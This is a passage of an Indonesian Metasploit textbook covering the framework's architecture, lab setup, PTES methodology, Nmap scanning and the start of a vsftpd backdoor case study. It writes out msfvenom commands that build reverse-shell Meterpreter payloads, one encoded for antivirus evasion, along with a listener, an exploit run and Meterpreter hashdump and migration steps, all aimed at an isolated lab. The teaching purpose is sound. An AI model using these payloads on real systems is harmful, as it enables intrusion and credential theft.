Metasploit dimulai pada tahun 2003 sebagai proyek HD Moore, awalnya ditulis dalam bahasa Perl sebagai alat portabel untuk riset eksploitasi. Pada tahun 2007 seluruh kerangka ditulis ulang dengan bahasa Ruby, yang memberikan fleksibilitas objek yang jauh lebih besar. Pada tahun 2009, perusahaan keamanan Rapid7 mengakuisisi proyek tersebut. Sejak itu Metasploit berkembang menjadi dua jalur: **Metasploit Framework** yang bersifat sumber terbuka dan gratis, serta **Metasploit Pro** yang komersial dengan antarmuka grafis dan fitur manajemen tingkat perusahaan. Dokumentasi resmi tersedia di dua tempat. Dokumentasi komunitas untuk Framework berada di docs.metasploit.com , mencakup instalasi, penggunaan, dan pengembangan modul. Dokumentasi produk Pro berada di docs.rapid7.com/metasploit , mencakup fitur GUI, manajemen proyek, kampanye, dan pelaporan otomatis.  
**6.2 Filosofi Desain**  
Kekuatan utama Metasploit adalah **modularitas** . Alih-alih menulis program eksploitasi tunggal untuk setiap kerentanan, Metasploit memisahkan komponen yang dapat dikombinasikan: sebuah exploit dapat dipasangkan dengan berbagai payload, dan payload dapat dienkode dengan berbagai encoder. Pemisahan ini berarti satu  
payload Meterpreter dapat digunakan kembali di ratusan exploit berbeda.  
**6.3 Lapisan Arsitektur**  
Secara garis besar, Metasploit tersusun atas tiga lapisan: pustaka (libraries),  
antarmuka (interfaces), dan modul (modules), ditambah plugin dan alat pendukung.  
  
|  |  |  |  
| - | - | - |  
| **Lapisan** |  **Komponen** |  **Peran** |  
| Libraries |  Rex |  Ruby Extension Library: soket, protokol, enkoding, |  
| transformasi teks, SSL |    |    |  
| MSF Core |  Mesin inti yang mengelola modul, sesi, dan event |    |  
| MSF Base |  API tingkat lebih tinggi yang dipakai antarmuka dan |    |  
| plugin |    |    |  
| Interfaces |  msfconsole |  Antarmuka baris perintah interaktif utama |  
| msfvenom |  Pembuat payload dan encoder dari baris perintah |    |  
| msfd / msfrpcd |  Daemon dan antarmuka RPC untuk otomasi |    |  
| Web UI (Pro) |  Antarmuka grafis komersial |    |  
| Modules |  exploit, payload, auxiliary, post, encoder,  nop, evasion |  Fungsionalitas yang dapat dipilih dan dijalankan |  
  
   
**6.4 Tujuh Jenis Modul**  
Memahami jenis modul adalah kunci menggunakan Metasploit secara efektif.  
**6.4.1 Exploit**  
Modul yang memanfaatkan kerentanan spesifik untuk mendapatkan akses. Diberi  
nama mengikuti platform dan layanan, mis. exploit/windows/smb/ms17_010_eternalblue .  
Setiap exploit menargetkan satu kerentanan tertentu dan biasanya memerlukan  
payload.  
**6.4.2 Payload**  
Kode yang berjalan di target setelah exploit berhasil. Ada tiga sub-tipe: *singles*  
(mandiri, lengkap), *stagers* (membuka kanal untuk mengunduh stage), dan *stages*  
(komponen besar yang diunduh stager). Contoh: windows/meterpreter/reverse_tcp .  
**6.4.3 Auxiliary**  
Modul yang tidak mengirim payload: pemindai, fuzzer, sniffer, brute-forcer, dan alat  
pengumpulan informasi. Contoh: auxiliary/scanner/portscan/tcp .  
**6.4.4 Post**  
Modul pasca-eksploitasi yang dijalankan setelah sesi diperoleh: pengumpulan  
kredensial, enumerasi sistem, eskalasi, pivoting. Contoh: post/windows/gather/hashdump .  
**6.4.5 Encoder**  
Mengubah bentuk payload untuk menghindari karakter buruk ( *bad characters* ) atau  
deteksi sederhana. Contoh klasik: x86/shikata_ga_nai .  
**6.4.6 NOP**  
Menghasilkan instruksi "no-operation" untuk mengisi dan menstabilkan payload,  
terutama pada eksploitasi buffer overflow.  
**6.4.7 Evasion**  
Modul yang dirancang khusus untuk membuat payload yang lebih sulit dideteksi  
antivirus. Diperkenalkan pada versi yang lebih baru.  
**6.5 Konvensi Penamaan Modul**  
Nama modul mencerminkan jalurnya di dalam sistem berkas Metasploit. Membaca  
nama memberi tahu banyak hal:  
exploit / windows / smb / ms17_010_eternalblue |         |        |     | tipe   platform  layanan  nama kerentanan  
**6.6 Staged vs Stageless; Reverse vs Bind**  
Dua keputusan penting saat memilih payload sudah diperkenalkan di ringkasan awal dan diperdalam di Bab 11. Secara ringkas: *staged* (tanda / ) mengirim payload dalam dua tahap untuk menghemat ruang; *stageless* (tanda \_ ) mengirim sekaligus untuk keandalan. *reverse* membuat target menghubungi penguji (menembus firewall keluar); *bind* membuka port di target untuk dihubungi penguji.  
Di dunia nyata yang penuh NAT dan firewall, payload reverse_tcp menjadi pilihan default karena koneksi keluar umumnya diizinkan sementara koneksi masuk diblokir.  
**7. Instalasi dan Antarmuka msfconsole**  
**7.1 Opsi Instalasi**  
Cara termudah adalah memakai Kali Linux atau Parrot OS yang sudah menyertakan  
Metasploit. Untuk sistem lain, installer omnibus resmi dari Rapid7 tersedia:  
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/\ config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall chmod 755 msfinstall  
./msfinstall  
Pada Kali, pembaruan dilakukan melalui manajer paket:  
sudo apt update && sudo apt install metasploit-framework  
**7.2 Memulai msfconsole**  
Perintah msfconsole membuka shell interaktif. Pada peluncuran pertama, Metasploit  
menampilkan banner dan statistik jumlah modul:  
\$ msfconsole =\[ metasploit v6.x.x                              \] + -- --=\[ 2300+ exploits - 1200+ auxiliary - 400+ post   \] + -- --=\[ 1500+ payloads - 46 encoders - 11 nops         \] + -- --=\[ 9 evasion                                       \] msf6 >  
**7.3 Perintah Inti**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| help |  Daftar perintah dan bantuan |  
| search |  Mencari modul |  
| use |  Memilih modul aktif |  
| info |  Menampilkan detail modul aktif |  
| show options |  Parameter yang dapat/harus diatur |  
| show payloads |  Payload kompatibel |  
| show targets |  Target yang didukung exploit |  
| set |  Menetapkan parameter |  
| setg |  Menetapkan parameter global |  
| unset / unsetg |  Menghapus parameter |  
| check |  Menguji kerentanan tanpa eksploitasi |  
| exploit / run |  Menjalankan modul |  
| back |  Keluar dari modul aktif |  
| sessions |  Mengelola sesi |  
| jobs |  Mengelola tugas latar belakang |  
| exit |  Keluar dari msfconsole |  
  
   
**7.4 Memahami search**  
**Perintah search mendukung penyaring yang kuat:**  
msf6 > search type:exploit platform:windows smb msf6 > search cve:2017-0144 msf6 > search name:vsftpd msf6 > search type:auxiliary scanner ssh msf6 > search rank:excellent type:exploit  
  
|  |  |  
| - | - |  
| **Penyaring** |  **Contoh** |  
| type |  type:exploit, type:auxiliary, type:post |  
| platform |  platform:windows, platform:linux |  
| cve |  cve:2017-0144 |  
| name |  name:eternalblue |  
| rank |  rank:excellent, rank:great |  
| author |  author:hdm |  
  
   
**7.5 Peringkat Modul (Module Ranking)**  
Setiap exploit memiliki peringkat keandalan, dari *manual* hingga *excellent* . Peringkat  
tinggi berarti exploit kecil kemungkinannya merusak target.  
  
|  |  |  
| - | - |  
| **Peringkat** |  **Arti** |  
| excellent |  Tidak akan merusak layanan; sangat andal |  
| great |  Memiliki target otomatis, andal |  
| good |  Target default yang umum |  
| normal |  Andal tetapi bergantung versi |  
| average / low |  Kurang andal |  
| manual |  Perlu konfigurasi manual; dapat tidak stabil |  
  
   
**7.6 Contoh Alur Dasar**  
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor msf6 exploit(...) > show options msf6 exploit(...) > set RHOSTS 192.168.56.101 msf6 exploit(...) > check msf6 exploit(...) > exploit  
Gunakan tombol Tab untuk melengkapi otomatis nama modul dan opsi. Gunakan setg untuk nilai yang berulang seperti LHOST agar tidak mengetik ulang di tiap  
modul.  
**8. Database, Workspace, dan Manajemen Data**  
**8.1 Mengapa Database Penting**  
Dalam pengujian nyata yang melibatkan puluhan atau ratusan host, mustahil mengingat semua temuan secara manual. Metasploit terintegrasi dengan PostgreSQL  
untuk menyimpan host, layanan, kerentanan, kredensial, dan loot secara persisten.  
**8.2 Inisialisasi Database**  
sudo msfdb init sudo systemctl enable --now postgresql msfconsole msf6 > db_status  
\[\*\] Connected to msf. Connection type: postgresql.  
**8.3 Workspace**  
Workspace memisahkan data antar-proyek atau antar-target, menjaga kerapian.  
msf6 > workspace                 # daftar workspace msf6 > workspace -a lab_internal # tambah workspace baru msf6 > workspace lab_internal    # pindah ke workspace msf6 > workspace -d lama         # hapus workspace  
**8.4 Perintah Data Utama**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| db_nmap |  Menjalankan Nmap dan menyimpan hasilnya |  
| db_import |  Mengimpor hasil scan eksternal (XML Nmap, .nessus) |  
| db_export -f xml |  Mengekspor seluruh data workspace |  
| hosts |  Daftar host yang diketahui |  
| services |  Daftar layanan dan port |  
| vulns |  Daftar kerentanan |  
| creds |  Daftar kredensial |  
| loot |  Daftar berkas/data terkumpul |  
| notes |  Catatan terkait host |  
  
   
**8.5 Contoh Alur Berbasis Database**  
msf6 > workspace -a demo_lab msf6 > db_nmap -sV 192.168.56.0/24 msf6 > hosts msf6 > services -p 445 msf6 > services -S vsftpd      # saring layanan berdasarkan kata kunci  
**8.6 Memanfaatkan Data untuk Menargetkan Modul**  
Banyak modul dapat membaca RHOSTS langsung dari database. Misalnya, setelah pemindaian, Anda dapat menjalankan modul terhadap semua host yang memiliki port 445 terbuka tanpa mengetik IP satu per satu, menggunakan sintaks seleksi layanan. Kemampuan ini menjadikan Metasploit sangat efisien pada jaringan besar.  
Praktik rapi: satu workspace per target/engagement. Pada akhir pengujian, ekspor  
workspace sebagai arsip bukti dan sumber data pelaporan.  
**9. Membangun Laboratorium yang Legal dan Terisolasi**  
Ini adalah bab praktis terpenting. Tanpa laboratorium yang benar, tidak ada target  
sah untuk berlatih. Prinsip utama: **laboratorium harus terisolasi total dari**  
**internet dan jaringan nyata.**  
**9.1 Perangkat yang Dibutuhkan**  
**Hypervisor** : VirtualBox (gratis) atau VMware Workstation Player.  
**RAM** : minimal 8 GB (16 GB disarankan) agar dapat menjalankan beberapa VM  
bersamaan.  
**Penyimpanan** : 60–100 GB kosong.  
**Virtualisasi** : aktifkan VT-x/AMD-V di BIOS.  
**9.2 Mesin dalam Laboratorium**  
  
|  |  |  |  
| - | - | - |  
| **Peran** |  **VM** |  **Catatan** |  
| Penyerang |  Kali Linux |  Berisi Metasploit, Nmap, Bettercap, dll |  
| Target Linux |  Metasploitable 2 |  Layanan jaringan klasik yang rentan |  
| Target campuran |  Metasploitable 3 |  Varian Windows & Linux lebih modern |  
| Target web |  DVWA / OWASP Juice Shop |  Latihan kerentanan web |  
| Target Windows |  VM Windows lama tak-patch |  Untuk SMB/RDP (buat sendiri, legal) |  
  
   
**9.3 Konfigurasi Jaringan yang Aman**  
Selalu gunakan mode jaringan **Host-Only** atau **Internal Network** . JANGAN gunakan mode **Bridged** , karena itu menempatkan mesin yang sengaja rentan di jaringan nyata Anda, di mana mereka dapat diserang pihak luar — berbahaya dan berpotensi melanggar hukum.  
Langkah di VirtualBox: File → Host Network Manager → buat jaringan host-only (mis. 192.168.56.0/24). Lalu pada setiap VM, atur adapter ke "Host-Only Adapter" yang sama. Dengan ini seluruh VM saling terhubung tetapi terputus dari internet dan LAN rumah.  
**9.4 Memasang Metasploitable 2**  
- **Unduh dari sumber resmi (Rapid7/SourceForge), lalu ekstrak.**  
- **Di VirtualBox: New -> gunakan berkas VMDK yang sudah ada.**  
- **Adapter: Host-Only.**  
**Login default: msfadmin / msfadmin msfadmin@metasploitable:\~\$ ifconfig**  
**Catat IP, mis. 192.168.56.101**  
**9.5 Verifikasi Konektivitas**  
**Dari Kali ping -c 3 192.168.56.101 nmap -sn 192.168.56.0/24     # host discovery di segmen lab**  
**9.6 Menggunakan Snapshot**  
Setelah setiap latihan yang mengubah target (memasang payload, mengubah berkas), kembalikan VM ke *snapshot* bersih. Ini menjaga reproduksibilitas dan  
menghapus semua jejak latihan. Buat snapshot "clean" segera setelah instalasi.  
**9.7 Platform Laboratorium Daring yang Sah**  
Selain lab lokal, platform berikut menyediakan target legal di lingkungan terkelola:  
**TryHackMe** — jalur belajar terstruktur, ramah pemula.  
**Hack The Box** — mesin menantang, komunitas besar.  
**PortSwigger Web Security Academy** — gratis, fokus web.  
**OffSec Proving Grounds** — latihan bergaya OSCP.  
**VulnHub** — koleksi VM boot-to-root untuk diunduh.  
**10. Metodologi Pengujian Penetrasi (PTES)**  
*Penetration Testing Execution Standard* menstandarkan proses pengujian menjadi  
tahap-tahap berurutan. Metodologi mencegah pekerjaan acak dan memastikan  
cakupan menyeluruh.  
**10.1 Tujuh Tahap PTES**  
  
|  |  |  |  
| - | - | - |  
| **Tahap** |  **Aktivitas** |  **Peran Metasploit** |  
| 1. Pre-engagement |  Lingkup, izin, RoE, kesepakatan |  — (administratif) |  
| 2. Intelligence Gathering |  OSINT, enumerasi, pemetaan |  Modul auxiliary/gather |  
| 3. Threat Modeling |  Identifikasi aset & ancaman |  Basis data host/service |  
| 4. Vulnerability Analysis |  Temukan kelemahan |  Scanner, db_nmap, impor Nessus |  
| 5. Exploitation |  Buktikan kelemahan dapat dieksploitasi |  Modul exploit + payload |  
| 6. Post-Exploitation |  Nilai dampak, eskalasi, pivot |  Meterpreter, modul post |  
| 7. Reporting |  Dokumentasi temuan & rekomendasi |  Ekspor data, loot, laporan Pro |  
  
   
**10.2 Kerangka Lain**  
Selain PTES, ada kerangka lain yang saling melengkapi:  
**OWASP Testing Guide** — fokus aplikasi web.  
**OSSTMM** — metodologi pengujian keamanan terbuka.  
**NIST SP 800-115** — panduan teknis penilaian keamanan.  
**MITRE ATT&CK** — basis pengetahuan taktik dan teknik penyerang, berguna untuk  
pemetaan dan pelaporan.  
**10.3 Prinsip Metodologis**  
1. **Jangan melompati tahap.** Eksploitasi tanpa pemetaan menyeluruh adalah  
tebakan.  
1. **Dokumentasikan segalanya seiring jalan.** Catatan real-time menyelamatkan  
pelaporan.  
1. **Minimalkan dampak.** Pilih modul dengan peringkat tinggi; hindari DoS kecuali  
diizinkan.  
1. **Verifikasi, jangan percaya buta.** Pemindai menghasilkan false positive;  
buktikan.  
Metodologi membedakan penguji profesional dari script kiddie. Yang pertama mengikuti proses yang dapat direproduksi dan dipertanggungjawabkan; yang kedua hanya menembakkan alat secara acak.  
**11. Payload, msfvenom, dan Encoder**  
**11.1 Anatomi Payload**  
Payload adalah kode yang dieksekusi di target setelah eksploitasi. Pemilihan payload  
memengaruhi keandalan dan kemampuan pasca-eksploitasi. Tiga kategori utama:  
**Single (inline/stageless)**  
Payload lengkap dikirim sekaligus. Andal pada koneksi tidak stabil, tetapi besar.  
**Stager**  
Payload kecil yang membangun koneksi dan mengunduh stage.  
**Stage**  
Komponen besar (mis. Meterpreter) yang diunduh oleh stager.  
**11.2 Membaca Nama Payload**  
windows/x64/meterpreter/reverse_tcp |      |        |           | platform arsitektur payload  metode koneksi windows/meterpreter_reverse_tcp   <- tanda "\_" = stageless windows/meterpreter/reverse_tcp   <- tanda "/" = staged  
**11.3 msfvenom**  
msfvenom menggabungkan pembuat payload dan encoder dalam satu alat baris perintah. Dalam konteks sah, ia dipakai untuk menguji apakah suatu sistem milik sendiri/klien akan mengeksekusi berkas tak tepercaya, dan untuk menguji keandalan deteksi antivirus/EDR.  
**Opsi penting msfvenom -p  LHOST= LPORT= -f  -o** # Melihat daftar msfvenom --list payloads msfvenom --list formats msfvenom --list encoders  
**11.3.1 Contoh untuk Berbagai Platform (Lab)**  
**Linux ELF msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.56.1 \ LPORT=4444 -f elf -o uji_linux.elf # Windows EXE msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.1 \ LPORT=4444 -f exe -o uji_win.exe # Web PHP msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.56.1 \ LPORT=4444 -f raw -o uji.php # Python msfvenom -p python/meterpreter/reverse_tcp LHOST=192.168.56.1 \ LPORT=4444 -f raw -o uji.py**  
**11.4 Format Keluaran**  
  
|  |  |  
| - | - |  
| **Format** |  **Kegunaan** |  
| exe |  Executable Windows |  
| elf |  Executable Linux |  
| raw |  Byte mentah (untuk disisipkan) |  
| php, asp, jsp, war |  Payload web |  
| python, bash, powershell |  Skrip |  
| c, ruby, java |  Shellcode untuk pengembangan |  
  
   
**11.5 Handler: Mendengarkan Koneksi**  
Payload reverse memerlukan pendengar (listener) di sisi penguji. Modul multi/handler berperan sebagai pendengar universal:  
msf6 > use exploit/multi/handler msf6 > set payload linux/x64/meterpreter/reverse_tcp msf6 > set LHOST 192.168.56.1 msf6 > set LPORT 4444 msf6 > run  
**11.6 Encoder dan Realitas Evasi Modern**  
Encoder seperti shikata_ga_nai secara historis dipakai untuk menghindari deteksi  
berbasis-signature dan menghapus karakter buruk. **Namun pada EDR modern,**  
**encoding sederhana tidak lagi efektif** karena deteksi kini berbasis perilaku dan  
memori, bukan sekadar tanda tangan statis.  
**Contoh penggunaan encoder dan iterasi msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.56.1 \ LPORT=4444 -e x86/shikata_ga_nai -i 5 -f exe -o uji.exe**  
Nilai edukatifnya justru untuk sisi bertahan: tim keamanan belajar bahwa deteksi tidak boleh bergantung pada signature statis, melainkan harus memantau perilaku  
proses, pemanggilan API mencurigakan, dan anomali jaringan.  
**11.7 Bad Characters**  
Dalam eksploitasi buffer overflow, karakter tertentu (mis. \x00 null byte) dapat  
merusak payload. Proses mengidentifikasi dan menghindari *bad characters* adalah  
bagian penting pengembangan exploit tingkat lanjut, dan encoder membantu  
menghasilkan payload yang bebas dari karakter tersebut.  
**12. Meterpreter secara Mendalam**  
**12.1 Apa itu Meterpreter**  
Meterpreter ( *Meta-Interpreter* ) adalah payload canggih yang berjalan sepenuhnya di  
memori target, tanpa menulis ke disk, sehingga lebih sulit dideteksi dan tidak  
meninggalkan jejak berkas yang mencolok. Ia menyediakan antarmuka kaya untuk  
berinteraksi dengan target melalui kanal terenkripsi.  
**12.2 Keunggulan Meterpreter**  
Berjalan di memori (in-memory), menghindari penulisan disk.  
Komunikasi terenkripsi (TLS) dengan penguji.  
Dapat bermigrasi antar-proses untuk stabilitas dan siluman.  
Modular — kemampuan dapat dimuat sesuai kebutuhan.  
Mendukung banyak platform (Windows, Linux, Android, PHP, Python, Java).  
**12.3 Perintah Meterpreter — Sistem**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| sysinfo |  Informasi sistem target |  
| getuid |  Identitas pengguna saat ini |  
| getpid |  PID proses Meterpreter |  
| ps |  Daftar proses |  
| getprivs |  Hak istimewa yang dimiliki |  
| migrate |  Pindah ke proses lain |  
| shell |  Membuka shell sistem native |  
| getsystem |  Mencoba eskalasi ke SYSTEM (Windows) |  
| background |  Menyembunyikan sesi ke latar |  
  
   
**12.4 Perintah Meterpreter — Berkas**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| pwd / cd / ls |  Navigasi sistem berkas |  
| download |  Mengunduh berkas dari target |  
| upload |  Mengunggah berkas ke target |  
| cat |  Menampilkan isi berkas |  
| edit |  Menyunting berkas |  
| search -f |  Mencari berkas |  
| rm / mkdir |  Hapus / buat direktori |  
  
   
**12.5 Perintah Meterpreter — Jaringan**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| ipconfig / ifconfig |  Konfigurasi jaringan target |  
| route |  Tabel rute |  
| portfwd |  Penerusan port |  
| arp |  Tabel ARP target |  
| netstat |  Koneksi aktif |  
  
   
**12.6 Perintah Meterpreter — Pengumpulan & Dampak (Lab)**  
**Perintah Fungsi** hashdump Mengambil hash kata sandi (butuh hak admin) screenshot Tangkapan layar (bukti dampak) idletime Berapa lama pengguna idle run post/ Menjalankan modul pasca-eksploitasi Fitur seperti keyscan , webcam , atau record_mic ada dalam Meterpreter untuk membuktikan dampak dalam pengujian sah. Menggunakannya terhadap seseorang tanpa izin adalah pelanggaran serius UU ITE Pasal 31 (penyadapan) dan privasi. Dalam buku ini, fitur-fitur tersebut hanya disebut sebagai bukti dampak di laboratorium sendiri, bukan untuk digunakan terhadap orang lain.  
**12.7 Migrasi Proses**  
Setelah memperoleh sesi, memindahkan Meterpreter ke proses yang lebih stabil (mis.  
explorer.exe di Windows) menjaga sesi tetap hidup meski proses asal ditutup. Ini juga  
teknik yang dipelajari tim bertahan untuk mendeteksi injeksi proses yang mencurigakan.  
meterpreter > ps meterpreter > migrate 1234  
**12.8 Sesi dan Multi-Sesi**  
msf6 > sessions -l            # daftar sesi msf6 > sessions -i 2          # berinteraksi dengan sesi 2 msf6 > sessions -k 2          # mengakhiri sesi 2 msf6 > sessions -u 1          # upgrade shell biasa ke Meterpreter  
B A G I A N I I I  
**Katalog Studi Kasus Eksploitasi**  
Perjalanan praktis dari reconnaissance hingga eksploitasi, diikuti kumpulan studi  
kasus mendalam terhadap kerentanan nyata yang terdokumentasi — seluruhnya  
dipraktikkan di laboratorium sendiri.  
**13. Reconnaissance dan Information Gathering**  
**13.1 Pasif vs Aktif**  
Reconnaissance adalah fondasi setiap pengujian. **Recon pasif** mengumpulkan informasi tanpa menyentuh target langsung — melalui sumber publik seperti WHOIS,  
catatan DNS, mesin pencari, dan media sosial. **Recon aktif** mengirim paket ke target: ping, port scan, enumerasi layanan. Di laboratorium sendiri keduanya aman;  
dalam pengujian nyata, recon aktif harus berada di dalam ruang lingkup izin.  
**13.2 OSINT (Open-Source Intelligence)**  
Dalam pengujian terhadap organisasi (dengan izin), OSINT mengumpulkan informasi  
dari jejak publik: nama karyawan, alamat email, teknologi yang dipakai, subdomain.  
Alat umum meliputi theHarvester, Maltego, Recon-ng, dan pencarian Google lanjutan  
(Google Dorking). Metasploit sendiri memiliki beberapa modul gather untuk tujuan ini.  
**13.3 Enumerasi Layanan dengan Modul Auxiliary**  
Setelah host ditemukan, langkah berikutnya adalah mengidentifikasi layanan dan  
versinya. Modul auxiliary Metasploit sangat berguna:  
msf6 > use auxiliary/scanner/portscan/tcp msf6 > set RHOSTS 192.168.56.101 msf6 > set PORTS 1-1000 msf6 > run  
Modul deteksi versi per-layanan membantu memetakan permukaan serang:  
  
|  |  |  
| - | - |  
| **Modul** |  **Fungsi** |  
| auxiliary/scanner/ftp/ftp_version |  Versi layanan FTP |  
| auxiliary/scanner/ssh/ssh_version |  Versi SSH |  
| auxiliary/scanner/smb/smb_version |  Versi SMB/Samba |  
| auxiliary/scanner/http/http_version |  Server web |  
| auxiliary/scanner/mysql/mysql_version |  Versi MySQL |  
| auxiliary/scanner/smtp/smtp_version |  Server email |  
| auxiliary/scanner/snmp/snmp_enum |  Enumerasi SNMP |  
  
   
**13.4 Enumerasi SMB (Contoh Mendalam)**  
SMB adalah tambang emas informasi pada jaringan Windows/Samba. Enumerasi  
dapat mengungkap nama host, domain, share, dan terkadang pengguna:  
msf6 > use auxiliary/scanner/smb/smb_version msf6 > set RHOSTS 192.168.56.101 msf6 > run  
- \[\*\] 192.168.56.101:445 - SMB Detected (versions:1) (preferred dialect:...)  
\[\*\] Host could be Samba 3.x  
**13.5 Menyimpan dan Meninjau Hasil**  
Dengan database aktif, seluruh hasil enumerasi tersimpan otomatis. Tinjau dengan:  
msf6 > hosts msf6 > services msf6 > services -p 445 -c port,proto,name,info  
Luangkan waktu pada tahap ini. Setiap layanan yang teridentifikasi beserta versinya adalah petunjuk menuju kerentanan yang spesifik. Reconnaissance yang menyeluruh membuat tahap-tahap berikutnya jauh lebih mudah.  
**14. Scanning: Integrasi Nmap dengan Metasploit**  
Nmap ( *Network Mapper* ) adalah alat pemetaan jaringan paling penting di dunia  
keamanan. Integrasinya dengan Metasploit adalah salah satu kombinasi alat yang  
paling sering dipakai.  
**14.1 Dasar Nmap**  
  
|  |  |  
| - | - |  
| **Opsi** |  **Arti** |  
| -sS |  SYN scan (cepat, "half-open") |  
| -sT |  TCP connect scan (lengkap) |  
| -sU |  UDP scan |  
| -sV |  Deteksi versi layanan |  
| -O |  Deteksi sistem operasi |  
| -p- |  Pindai semua 65535 port |  
| -p 80,443 |  Port tertentu |  
| -A |  Agresif (versi+OS+skrip+traceroute) |  
| -T0..-T5 |  Kecepatan (0 lambat, 5 cepat) |  
| -sC |  Skrip NSE default |  
| --script |  Skrip NSE tertentu |  
| -oX |  Simpan keluaran XML |  
| -oN |  Simpan keluaran normal |  
  
   
**14.2 db_nmap — Nmap Terintegrasi**  
Perintah db_nmap menjalankan Nmap dari dalam msfconsole dan menyimpan hasilnya langsung ke database:  
msf6 > db_nmap -sV -sC -O 192.168.56.101  
Setiap port, layanan, versi, dan dugaan OS otomatis masuk ke tabel hosts dan  
services .  
**14.3 Membaca Hasil Pemindaian**  
msf6 > services Services ======== host            port  proto  name     state  info ----            ----  -----  ----     -----  ---192.168.56.101  21    tcp    ftp      open   vsftpd 2.3.4 192.168.56.101  22    tcp    ssh      open   OpenSSH 4.7p1 192.168.56.101  23    tcp    telnet   open   Linux telnetd 192.168.56.101  25    tcp    smtp     open   Postfix smtpd 192.168.56.101  80    tcp    http     open   Apache 2.2.8 192.168.56.101  139   tcp    smb      open   Samba 3.x 192.168.56.101  445   tcp    smb      open   Samba 3.0.20 192.168.56.101  3306  tcp    mysql    open   MySQL 5.0.51a 192.168.56.101  5432  tcp    postgres open   PostgreSQL 8.3 192.168.56.101  6667  tcp    irc      open   UnrealIRCd  
**14.4 Nmap Mandiri + Impor**  
**Terminal biasa nmap -sV -p- -oX fullscan.xml 192.168.56.101 # Di dalam msfconsole msf6 > db_import fullscan.xml**  
**14.5 Nmap Scripting Engine (NSE)**  
NSE memperluas Nmap dengan ratusan skrip Lua untuk deteksi kerentanan, enumerasi, dan bahkan eksploitasi ringan. Skrip dikelompokkan dalam kategori  
(default, discovery, vuln, safe, intrusive, auth, brute).  
**Deteksi kerentanan SMB terkenal nmap --script smb-vuln-ms17-010 -p445 192.168.56.0/24 -oX smb_vuln.xml # Enumerasi HTTP nmap --script http-enum -p80 192.168.56.101 # Semua skrip "vuln" nmap --script vuln 192.168.56.101**  
  
|  |  |  
| - | - |  
| **Kategori NSE** |  **Isi** |  
| default/safe |  Skrip aman, dijalankan dengan  -sC |  
| discovery |  Penemuan informasi tambahan |  
| vuln |  Deteksi kerentanan spesifik |  
| auth |  Terkait autentikasi |  
| brute |  Serangan brute-force |  
| intrusive |  Berpotensi mengganggu target |  
  
   
**14.6 Alur Terpadu**  
Alur khas: db_nmap -sV untuk pemetaan cepat, lalu Nmap NSE --script vuln untuk deteksi kerentanan, impor hasil, dan tinjau dengan services serta vulns . Hasil ini langsung menuntun pemilihan modul exploit di bab-bab berikutnya.  
Nmap dan Metasploit saling melengkapi sempurna: Nmap unggul dalam pemetaan dan deteksi, Metasploit unggul dalam eksploitasi. Database yang dibagikan  
menyatukan keduanya menjadi alur kerja yang mulus.  
**15. Analisis Kerentanan**  
**15.1 Dari Layanan ke Kerentanan**  
Setelah pemetaan, setiap pasangan *layanan + versi* dicocokkan dengan kerentanan  
yang diketahui. Misalnya "vsftpd 2.3.4" dikenal memiliki backdoor (CVE-2011-2523);  
"Samba 3.0.20" rentan terhadap command injection (CVE-2007-2447). Proses ini  
mengubah daftar layanan menjadi daftar peluang eksploitasi.  
**15.2 Alat Pencocokan Kerentanan**  
**searchsploit (Exploit-DB lokal) searchsploit vsftpd 2.3.4 searchsploit samba 3.0.20 searchsploit "Apache 2.2" # Pencarian internal Metasploit msf6 > search vsftpd msf6 > search cve:2007-2447 msf6 > search samba type:exploit**  
**15.3 Integrasi Pemindai Kerentanan**  
Untuk cakupan lebih luas, pemindai kerentanan profesional dapat digunakan dan  
hasilnya diimpor ke Metasploit:  
**Nessus** (Tenable) — ekspor .nessus , lalu db_import .  
**OpenVAS / Greenbone** — ekspor XML, lalu impor.  
msf6 > db_import hasil_nessus.nessus msf6 > vulns  
**15.4 Menilai dan Memprioritaskan**  
Tidak semua kerentanan setara. Prioritaskan berdasarkan skor CVSS, kemudahan  
eksploitasi, dan dampak terhadap aset kritis. Kerentanan Critical pada server yang  
menyimpan data sensitif jauh lebih mendesak daripada kerentanan Low pada mesin  
uji.  
**15.5 Validasi dengan check**  
**Validasi, jangan percaya buta.** Pemindai otomatis kerap menghasilkan *false positive* . Banyak modul exploit Metasploit menyediakan perintah check yang menguji apakah target benar-benar rentan tanpa benar-benar mengeksploitasi.  
Selalu jalankan check bila tersedia sebelum eksploitasi.  
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor msf6 > set RHOSTS 192.168.56.101 msf6 > check \[+\] 192.168.56.101:21 - The target is vulnerable.  
**15.6 Pola Studi Kasus di Bab Berikut**  
Mulai Bab 16, setiap studi kasus mengikuti struktur baku berikut:  
1. **Latar belakang kerentanan** — apa dan mengapa.  
2. **Identifikasi** — bagaimana menemukannya lewat scanning.  
3. **Modul dan konfigurasi** — modul Metasploit yang dipakai.  
4. **Eksekusi** — langkah eksploitasi di lab.  
5. **Pasca-eksploitasi** — apa yang dilakukan setelah akses.  
6. **Dampak dunia nyata** — mengapa ini penting.  
7. **Deteksi dan mitigasi** — cara bertahan.  
**16. Studi Kasus: FTP — vsftpd 2.3.4 Backdoor**  
**16.1 Latar Belakang**  
vsftpd ("Very Secure FTP Daemon") adalah server FTP populer untuk Linux. Pada tahun 2011, arsip kode sumber versi 2.3.4 di situs distribusi resminya sempat disusupi oleh penyerang yang menyisipkan *backdoor* . Kerentanan ini diberi pengenal CVE-2011-2523. Backdoor dipicu knama pengguna yang dikirim saat login mengandung urutan karakter ":)" (smiley); server kemudian membuka shell perintah pada port 6200.  
**16.2 Identifikasi**  
msf6 > db_nmap -sV -p21 192.168.56.101 \[\*\] Nmap: 21/tcp open ftp vsftpd 2.3.4 msf6 > search vsftpd  
Hasil pemindaian menunjukkan versi 2.3.4 — tanda bahaya yang langsung dikenali.  
**16.3 Modul dan Konfigurasi**  
